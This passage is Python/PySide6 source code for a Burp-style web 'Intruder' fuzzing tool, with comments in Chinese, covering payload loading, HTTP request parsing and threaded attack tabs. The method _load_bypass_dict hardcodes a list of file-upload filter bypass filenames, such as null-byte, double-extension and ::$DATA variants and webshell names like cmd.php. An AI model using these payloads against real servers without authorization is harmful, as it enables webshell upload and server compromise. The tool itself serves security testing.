                self.response_viewer._update_render_view()
            except Exception:
                pass
    
    def _clear_payloads(self):
        self.payload_input.clear()
        idx = self.payload_set_combo.currentIndex()
        if idx >= 0:
            self.payload_sets[idx] = []
    
    def _load_payload_file(self):
        filename, _ = QFileDialog.getOpenFileName(self, "选择Payload文件", "", "文本文件 (*.txt)")
        if filename:
            try:
                with open(filename, 'r', encoding='utf-8') as f:
                    payloads = [line.strip() for line in f if line.strip()]
                self.payload_input.setPlainText('\n'.join(payloads))
                idx = self.payload_set_combo.currentIndex()
                if idx >= 0:
                    self.payload_sets[idx] = payloads
            except Exception as e:
                QMessageBox.critical(self, "错误", f"加载失败: {str(e)}")
    
    def _load_bypass_dict(self):
        # 【更新】扩展bypass字典
        bypass_payloads = [
            # 基础扩展名绕过
            "shell.php", "shell.php.", "shell.php5", "shell.php4", "shell.php3", "shell.php2",
            "shell.phtml", "shell.pht", "shell.phps", "shell.phar", "shell.php7", "shell.php8",
            "shell.asp", "shell.asp", "shell.aspx", "shell.cer", "shell.cdi",
            "shell.jsp", "shell.jspx", "shell.jsw", "shell.jsf", "shell.jhtml",
            "shell.cshtml", "shell.cfm", "shell.htaccess",
            "shell.jpg", "shell.png", "shell.gif", "shell.pdf", "shell.html", "shell.htm",
            
            # 【新增】双扩展名绕过
            "shell.jpg.php", "shell.jpg.php5", "shell.jpg.phtml",
            "shell.png.php", "shell.png.jsp",
            "shell.gif.php", "shell.gif.aspx",
            "shell.html.php", "shell.htm.php",
            
            # 【新增】点号填充
            "shell.php.", "shell.php...", "shell.php....",
            "shell.asp...", "shell.jsp....",
            
            # 【新增】空格和特殊字符
            "shell.php ", "shell.php%20",
            "shell.php%0a", "shell.php%0d", "shell.php%09", "shell.php%0a%0d",
            "shell.php\x00.jpg", "shell.php\x00.png",
            
            # 【新增】大小写绕过
            "shell.PHP", "shell.PhP", "shell.pHp", "shell.Php", "shell.pHP",
            "shell.ASP", "shell.ASPX", "shell.JSP",
            
            # 【新增】Windows特性
            "shell.php::$DATA", "shell.asp::$DATA", "shell.jsp::$DATA",
            "shell.php:.jpg", "shell.asp:.jpg", "shell.jsp:.jpg",
            "shell.php.", "shell.php.txt",
            
            # 【新增】00截断变体
            "shell.php%00", "shell.php%00.jpg", "shell.php%00.png", "shell.php%00.gif",
            "shell.php%0a", "shell.php%0a.jpg", "shell.php%0d.jpg",
            "shell.php\x00.jpg", "shell.php\n.jpg",
            
            # 【新增】分号和点号混合
            "shell.php;.jpg", "shell.php;.png", "shell.php;.gif",
            "shell.asp;.jpg", "shell.jsp;.jpg",
            
            # 【新增】HTM绕过
            "shell.htaccess", "shell.htaccess.jpg",
            "shell.xhtml", "shell.xhtml.php",
            
            # 【新增】常见WebShell名称
            "cmd.php", "backdoor.php", "webshell.php", "upload.php", "test.php", "shell.php",
            "x.php", "a.php", "c.php", "l.php", "s.php", "z.php",
            
            # 【新增】MIME伪造扩展名（配合Content-Type绕过）
            "shell.jpg", "shell.png", "shell.gif", "shell.bmp", "shell.webp",
            "shell.jpeg", "shell.JPEG", "shell.Jpg",
        ]
        self.payload_input.setPlainText('\n'.join(bypass_payloads))
        idx = self.payload_set_combo.currentIndex()
        if idx >= 0:
            self.payload_sets[idx] = bypass_payloads
    
    def _parse_request(self, req_text: str):
        lines = req_text.strip().splitlines()
        if not lines:
            return None, None, None, None
        
        first_line = lines[0].strip()
        parts = first_line.split(' ')
        if len(parts) < 2:
            return None, None, None, None
        
        method = parts[0]
        url = parts[1]
        
        headers = {}
        body_start = 0
        for i, line in enumerate(lines[1:], 1):
            if line.strip() == '':
                body_start = i + 1
                break
            if ':' in line:
                key, value = line.split(':', 1)
                headers[key.strip()] = value.strip()
        
        body = '\n'.join(lines[body_start:]) if body_start > 0 else ''

        if url.startswith('/'):
            host = headers.get('Host') or headers.get('host') or ''
            host = host.strip()
            if host:
                # 【修复】参照最近一次载入的 URL 推断协议，https 目标不再被硬编码按 http 发出
                ref = (getattr(self, '_ref_url', '') or '').strip().lower()
                scheme = 'https' if ref.startswith('https://') else 'http'
                url = f"{scheme}://{host}{url}"
        return method, url, headers, body
    
    def _start_attack(self):
        # 【修复】内部异常不再无声：此前 _start_attack 抛异常时 worker 未创建、
        # 无任何提示（按钮态错乱、用户不知道为什么没反应）。统一捕获并上报。
        try:
            self._start_attack_inner()
        except Exception as e:
            import traceback
            tb = traceback.format_exc(limit=6)
            self.error_signal.emit(f"启动攻击失败: {e}\n{tb.splitlines()[-1] if tb else ''}")

    def _start_attack_inner(self):
        # 先保存当前输入框中的payload到当前集合
        payloads_text = self.payload_input.toPlainText().strip()
        if payloads_text:
            payloads = [p.strip() for p in payloads_text.split('\n') if p.strip()]
            idx = self.payload_set_combo.currentIndex()
            if idx >= 0:
                self.payload_sets[idx] = payloads
        
        # 检查是否有任何payload集合
        total_payloads = sum(len(ps) for ps in self.payload_sets)
        if total_payloads == 0:
            QMessageBox.warning(self, "警告", "请输入payload")
            return
        
        # 检查每个集合是否为空
        for i, ps in enumerate(self.payload_sets):
            if not ps:
                QMessageBox.warning(self, "警告", f"Payload集合 {i+1} 为空")
                return
        
        req_text = self.req_edit.toPlainText()
        method, url, headers, body = self._parse_request(req_text)
        
        if not url:
            QMessageBox.warning(self, "警告", "请求格式不正确")
            return
        
        if '§' not in req_text:
            QMessageBox.warning(self, "警告", "请使用 § § 标记payload位置")
            return
        
        self.results_table.setRowCount(0)
        # 保持与字典/实际发包序一致；攻击期间允许用户手动排序会造成“结果错位”错觉。
        self.results_table.setSortingEnabled(False)
        self.detail_text.clear()
        self.detail_status.setText("")
        self.detail_length.setText("")
        self.detail_payload.setText("")
        self.progress_bar.setMaximum(1)
        self.progress_bar.setValue(0)
        
        base_request = {'url': url, 'method': method, 'headers': headers, 'body': body}
        
        # 【关键修复】传递所有payload集合，而不仅仅是当前选中的
        self.worker = IntruderWorker(
            base_request=base_request,
            payloads=self.payload_sets,  # 使用所有集合
            attack_mode=self.current_mode,
            threads=self.thread_spin.value(),
            follow_redirects=self.follow_redirects_cb.isChecked()
        )
        
        self.worker.result_ready.connect(self._on_result)
        self.worker.progress_update.connect(self._on_progress)
        self.worker.finished_signal.connect(self._on_finished)
        self.worker.error_signal.connect(self._on_error)
        # 【修复】运行中 worker 移交容器持有，finished 后统一清理，
        # 关标签/停止攻击时不再丢引用（防 QThread 运行中析构崩溃）
        self._register_worker(self.worker)
        
        self.start_btn.setEnabled(False)
        self.stop_btn.setEnabled(True)
        self.status_label.setText("攻击中...")
        self.status_label.setStyleSheet(f"color: {COLORS['accent']}; font-weight: bold;")
        
        self.worker.start()
    
    def _register_worker(self, worker):
        """把运行中的 worker 移交容器统一持有，线程退出后 discard + deleteLater。"""
        container = getattr(self, '_container', None)
        if container is None:
            return
        try:
            container._running_workers.add(worker)
        except Exception:
            pass

        def _cleanup():
            try:
                container._running_workers.discard(worker)
            except Exception:
                pass
            try:
                worker.deleteLater()
            except Exception:
                pass

        try:
            # QThread 内建 finished（run() 返回后触发），此时 deleteLater 才安全
            worker.finished.connect(_cleanup)
        except Exception:
            pass
    
    @staticmethod
    def _disconnect_worker_signals(worker):
        """断开 worker 指向本 tab 的全部信号：停止后残留信号会污染下一次攻击。"""
        for signal in (worker.result_ready, worker.progress_update,
                       worker.finished_signal, worker.error_signal):
            try:
                signal.disconnect()
            except (TypeError, RuntimeError):
                pass
    
    def _stop_attack(self):
        worker = getattr(self, 'worker', None)
        if worker:
            # 【修复】先断开全部信号再协作停止；引用移交 _running_workers 容器，
            # 等 finished 回调清理，不在 isFinished 假设下置 None 丢引用。
            self._disconnect_worker_signals(worker)
            worker.stop()
            self.worker = None
        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        self.status_label.setText("已停止")
        self.status_label.setStyleSheet(f"color: {COLORS['text_secondary']};")
    
    def _on_result(self, result: dict):
        row = self.results_table.rowCount()
        self.results_table.insertRow(row)
        
        # 【修复】使用SortableTableWidgetItem以支持排序
        self.results_table.setItem(row, 0, SortableTableWidgetItem(str(result['index'] + 1)))
        
        payload_item = SortableTableWidgetItem(result['payload'])
        payload_item.setToolTip(result['payload'])
        self.results_table.setItem(row, 1, payload_item)
        
        status_code = result['status_code']
        status_item = SortableTableWidgetItem(str(status_code))
        if 200 <= status_code < 300:
            status_item.setForeground(QColor(COLORS['success']))
        elif 300 <= status_code < 400:
            status_item.setForeground(QColor(COLORS['warning']))
        elif status_code >= 400:
            status_item.setForeground(QColor(COLORS['danger']))
        self.results_table.setItem(row, 2, status_item)
        
        # 【修复】使用SortableTableWidgetItem以支持排序
        length_item = SortableTableWidgetItem(str(result['length']))
        self.results_table.setItem(row, 3, length_item)
        
        # 修复 TypeError: 'NoneType' object is not subscriptable
        error = result.get('error', '') or ''
        error_item = QTableWidgetItem(error[:30] if error else '')
        if error:
            error_item.setForeground(QColor(COLORS['danger']))
        self.results_table.setItem(row, 4, error_item)
        
        # 存储完整结果数据
        status_item.setData(Qt.UserRole, result)
        
        # 排序后滚动到底部可能不适合，改为选择当前行
        self.results_table.selectRow(row)
    
    def _on_progress(self, current: int, total: int):
        self.progress_bar.setMaximum(total)
        self.progress_bar.setValue(current)
        self.status_label.setText(f"{current}/{total}")
    
    def _on_finished(self):
        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        # 【修复】攻击前为防排序错位关闭了排序，结束后恢复
        self.results_table.setSortingEnabled(True)
        self.progress_bar.setValue(self.progress_bar.maximum())
        self.status_label.setText("完成")
        self.status_label.setStyleSheet(f"color: {COLORS['success']}; font-weight: bold;")
    
    def _on_error(self, error_msg: str):
        QMessageBox.critical(self, "错误", error_msg)
        self.start_btn.setEnabled(True)
        self.stop_btn.setEnabled(False)
        # 【修复 P3】错误路径同样要恢复排序与进度条（此前报错后排序永久关闭）
        self.results_table.setSortingEnabled(True)
        self.progress_bar.setValue(self.progress_bar.maximum())
        self.status_label.setText("错误")
        self.status_label.setStyleSheet(f"color: {COLORS['danger']};")
    
    def _show_result_detail(self, item):
        row = item.row()
        status_item = self.results_table.item(row, 2)
        if status_item:
            result = status_item.data(Qt.UserRole)
            if result:
                self.detail_status.setText(f"状态码: {result['status_code']}")
                self.detail_length.setText(f"长度: {result['length']} bytes")
                self.detail_payload.setText(f"Payload: {result['payload']}")
                redirect_note = result.get('redirect_location', '')
                if redirect_note:
                    self.detail_status.setText(
                        f"状态码: {result['status_code']} | Location: {redirect_note}"
                    )
                
                # 显示请求
                request_str = result.get('request', '')
                self.request_text.setPlainText(request_str)
                
                # 【修复】使用ResponseViewerWidget显示响应（支持Render视图）
                if hasattr(self, 'response_viewer'):
                    # 【修复】从请求中提取URL信息
                    url = ''
                    request_str = result.get('request', '')
                    if request_str:
                        lines = request_str.split('\n')
                        if lines and ' ' in lines[0]:
                            parts = lines[0].split(' ')
                            if len(parts) >= 2:
                                url_path = parts[1]
                                # 从请求头中提取Host
                                for line in lines[1:]:
                                    if line.lower().startswith('host:'):
                                        host = line.split(':', 1)[1].strip()
                                        if host:
                                            # 构造完整URL - 【修复】正确判断 HTTPS
                                            # 检查是否包含端口号，以及是否可能是 HTTPS
                                            is_https = False
                                            if ':' in host:
                                                port = host.split(':')[-1]
                                                is_https = port == '443'
                                            scheme = 'https' if is_https else 'http'
                                            url = f"{scheme}://{host}{url_path}"
                                        break
                    
                    # 使用ResponseViewerWidget显示完整响应
                    response_dict = {
                        'status_code': result.get('status_code', 0),
                        'headers': result.get('headers', ''),
                        'body': result.get('body', ''),
                        'body_bytes': result.get('body_bytes', b''),
                        'url': url,
                        'time': 0.0,  # Intruder不记录时间
                        'error': result.get('error', '')
                    }
                    self.response_viewer.set_response_from_dict(response_dict)
                else:
                    # 回退到纯文本视图
                    headers = result.get('headers', '')
                    body = result.get('body', '')
                    response_str = f"HTTP/1.1 {result['status_code']}\n{headers}\n\n{body}"
                    self.response_text.setPlainText(response_str)
                
                # 兼容旧的detail_text
                full_response = (
                    f"HTTP/1.1 {result.get('status_code', 0)}\n"
                    f"{result.get('headers', '')}\n\n"
                    f"{result.get('body', '')}"
                )
                self.detail_text.setPlainText(full_response)

    def _show_results_menu(self, pos):
        menu = QMenu(self.results_table)
        copy_action = menu.addAction("复制选中内容")
        copy_action.triggered.connect(self._copy_results)
        menu.exec(self.results_table.viewport().mapToGlobal(pos))

    def _copy_results(self):
        ranges = self.results_table.selectedRanges()
        if not ranges:
            return
        rows = sorted({row for r in ranges for row in range(r.topRow(), r.bottomRow() + 1)})
        text = "\n".join("\t".join((self.results_table.item(row, col).text() if self.results_table.item(row, col) else "") for col in range(self.results_table.columnCount())) for row in rows)
        QApplication.clipboard().setText(text)
    
    def load_request(self, request_data: dict):
        """加载请求到Intruder

        【v1.4.1 二进制保真】代理转来的请求带 request_body_b64（原始字节）；
        二进制体按 latin-1 无损展示进模板（payload 标记 § 仍可打在 ASCII 结构上），
        发送时按 latin-1 还原原始字节，multipart 文件段不再被 UTF-8 编码改坏。
        """
        import base64 as _b64mod
        method = request_data.get('method', 'GET')
        url = request_data.get('url', '')
        # 记录完整 URL 供 _parse_request 对相对路径推断 http/https
        self._ref_url = url
        headers = request_data.get('request_headers', '')
        body = request_data.get('request_body', '')
        self._raw_body_b64 = request_data.get('request_body_b64')
        self._body_is_binary = False
        if self._raw_body_b64:
            try:
                raw = _b64mod.b64decode(self._raw_body_b64)
                try:
                    raw.decode('utf-8')
                except UnicodeDecodeError:
                    self._body_is_binary = True
                    body = raw.decode('latin-1')
            except Exception:
                self._raw_body_b64 = None

        # 构建请求模板
        req_text = f"{method} {url} HTTP/1.1\n{headers}\n\n{body}"
        self.req_edit.setPlainText(req_text)

class IntruderWidget(QWidget):
    """多标签页Intruder组件 (Burp-style)"""
    
    def __init__(self):
        super().__init__()
        self._tab_counter = 1
        # 【修复】保存已关闭的 widget 引用，避免立即 deleteLater 导致崩溃
        self._closed_tabs = []
        # 【修复】运行中 worker 的统一容器：关标签/停止攻击时移交到这里，
        # finished 回调中 discard + deleteLater，防止 QThread 运行中被析构
        self._running_workers = set()
        self._init_ui()
    
    def _init_ui(self):
        layout = QVBoxLayout(self)
        layout.setContentsMargins(0, 0, 0, 0)
        
        # 工具栏
        toolbar = QHBoxLayout()
        
        # 新建标签按钮
        self.new_tab_btn = QPushButton("+ 新建标签")
        self.new_tab_btn.setStyleSheet(f"background-color: {COLORS['success']}; color: white; font-weight: bold; padding: 5px 15px;")
        self.new_tab_btn.clicked.connect(self._on_new_tab)
        toolbar.addWidget(self.new_tab_btn)
        
        # 关闭标签按钮
        self.close_tab_btn = QPushButton("关闭标签")
        self.close_tab_btn.setStyleSheet(f"background-color: {COLORS['danger']}; color: white; padding: 5px 15px;")
        self.close_tab_btn.clicked.connect(self._on_close_tab)
        toolbar.addWidget(self.close_tab_btn)
        
        toolbar.addStretch()
        layout.addLayout(toolbar)
        
        # 标签栏 - 设置紧凑样式
        self.tab_bar = QTabBar()
        self.tab_bar.setTabsClosable(True)
        self.tab_bar.setMovable(True)
        self.tab_bar.setExpanding(False)  # 【新增】不自动扩展，保持固定大小
        self.tab_bar.setElideMode(Qt.ElideRight)  # 【新增】文本过长时省略
        self.tab_bar.setStyleSheet("""
            QTabBar::tab {
                min-width: 80px;
                max-width: 150px;
                padding: 5px 10px;
                margin-right: 2px;
            }
        """)
        self.tab_bar.tabCloseRequested.connect(self._on_tab_close_requested)
        self.tab_bar.currentChanged.connect(self._on_tab_changed)
        self.tab_bar.tabBarDoubleClicked.connect(self._on_tab_rename)
        # 【修复】tab_bar 可拖动时必须同步 content_stack 的 widget 顺序，否则索引会错位
        # （与 RepeaterWidget 的修复保持一致）
        self.tab_bar.tabMoved.connect(self._on_tab_moved)
        layout.addWidget(self.tab_bar)
        
        # 内容区域
        self.content_stack = QStackedWidget()
        layout.addWidget(self.content_stack, stretch=1)
        
        # 创建默认标签
        self._add_tab("Intruder 1")
    
    def _add_tab(self, name: str = None) -> int:
        """添加新标签"""
        if name is None:
            name = f"Intruder {self._tab_counter}"
        self._tab_counter += 1
        
        tab = IntruderTab(name, container=self)
        index = self.content_stack.addWidget(tab)
        tab_index = self.tab_bar.addTab(name)
        
        self.tab_bar.setCurrentIndex(tab_index)
        return tab_index
    
    def _on_new_tab(self):
        """新建标签"""
        self._add_tab()
    
    def _on_close_tab(self):
        """关闭当前标签"""
        current = self.tab_bar.currentIndex()
        if current >= 0:
            self._on_tab_close_requested(current)
    
    def _on_tab_close_requested(self, index: int):
        """关闭指定标签 - 【修复】应用 Repeater 相同的崩溃修复"""
        if self.tab_bar.count() <= 1:
            QMessageBox.information(self, "提示", "至少需要保留一个标签")
            return
        
        try:
            # index 合法性保护
            if index < 0 or index >= self.content_stack.count():
                return
            
            # 获取 widget 并安全停止 worker
            widget = self.content_stack.widget(index)
            if widget and isinstance(widget, IntruderTab):
                self._stop_tab_worker(widget)
            
            # 阻断信号避免级联触发
            from PySide6.QtCore import QSignalBlocker
            blocker_tab = QSignalBlocker(self.tab_bar)
            blocker_stack = QSignalBlocker(self.content_stack)
            if widget:
                try:
                    widget.blockSignals(True)
                except Exception:
                    pass
            
            try:
                if widget is not None:
                    # 【关键修复】缓存 widget 而非立即 deleteLater
                    widget.hide()
                    widget.setParent(None)
                    self._closed_tabs.append(widget)
                    self.content_stack.removeWidget(widget)
                    # 限制缓存数量
                    if len(self._closed_tabs) > 20:
                        old_widget = self._closed_tabs.pop(0)
                        try:
                            old_widget.deleteLater()
                        except Exception:
                            pass
                
                self.tab_bar.removeTab(index)
            finally:
                if widget:
                    try:
                        widget.blockSignals(False)
                    except Exception:
                        pass
                del blocker_stack
                del blocker_tab
            
            # 延迟修正 currentIndex
            if self.tab_bar.count() > 0:
                new_current = min(self.tab_bar.currentIndex(), self.tab_bar.count() - 1)
                if new_current < 0:
                    new_current = 0
                from PySide6.QtCore import QTimer
                QTimer.singleShot(50, lambda: self._safe_set_current(new_current))
                
        except Exception as e:
            print(f"关闭 Intruder 标签时出错: {e}")
            import traceback
            traceback.print_exc()
    
    def _stop_tab_worker(self, tab: IntruderTab):
        """安全停止 IntruderTab 的 worker：断开信号 + 协作停止，
        引用移交 _running_workers 容器等 finished 回调清理，不在运行中丢弃引用。"""
        try:
            worker = getattr(tab, 'worker', None)
            if not worker:
                return
            try:
                tab._disconnect_worker_signals(worker)
            except Exception:
                pass
            # 协作式停止；worker 已在 _start_attack 时登记进容器，
            # 线程退出后由 finished 回调 discard + deleteLater
            worker.stop()
            tab.worker = None
        except Exception:
            pass
    
    def _on_tab_moved(self, from_index: int, to_index: int):
        """同步 tab_bar 的拖动顺序到 content_stack（照抄 RepeaterWidget 的修复）"""
        try:
            if from_index == to_index:
                return
            if from_index < 0 or from_index >= self.content_stack.count():
                return
            w = self.content_stack.widget(from_index)
            if w is None:
                return
            # 阻断信号
            from PySide6.QtCore import QSignalBlocker
            blocker = QSignalBlocker(self.content_stack)
            try:
                self.content_stack.removeWidget(w)
                self.content_stack.insertWidget(to_index, w)
            finally:
                del blocker
        except Exception:
            pass
    
    def _safe_set_current(self, index: int):
        """安全设置当前标签"""
        try:
            if 0 <= index < self.tab_bar.count():
                self.tab_bar.setCurrentIndex(index)
            if 0 <= index < self.content_stack.count():
                self.content_stack.setCurrentIndex(index)
        except Exception:
            pass
    
    def _on_tab_changed(self, index: int):
        """切换标签"""
        if index >= 0:
            self.content_stack.setCurrentIndex(index)
    
    def _on_tab_rename(self, index: int):
        """重命名标签"""
        current_name = self.tab_bar.tabText(index)
        dialog = QInputDialog(self)
        dialog.setWindowTitle("重命名标签")
        dialog.setLabelText("请输入新名称:")
        dialog.setTextValue(current_name)
        dialog.resize(400, 150)
        if dialog.exec() == QInputDialog.Accepted:
            new_name = dialog.textValue()
            if new_name:
                self.tab_bar.setTabText(index, new_name)
    
    def load_request(self, request_data: dict, create_new_tab: bool = True):
        """加载请求到Intruder - 默认创建新标签"""
        if create_new_tab:
            # 创建新标签并加载请求
            tab_index = self._add_tab()
            current_widget = self.content_stack.widget(tab_index)
        else:
            # 加载到当前标签（兼容旧行为）
            current_widget = self.content_stack.currentWidget()
        
        if current_widget and isinstance(current_widget, IntruderTab):
            current_widget.load_request(request_data)
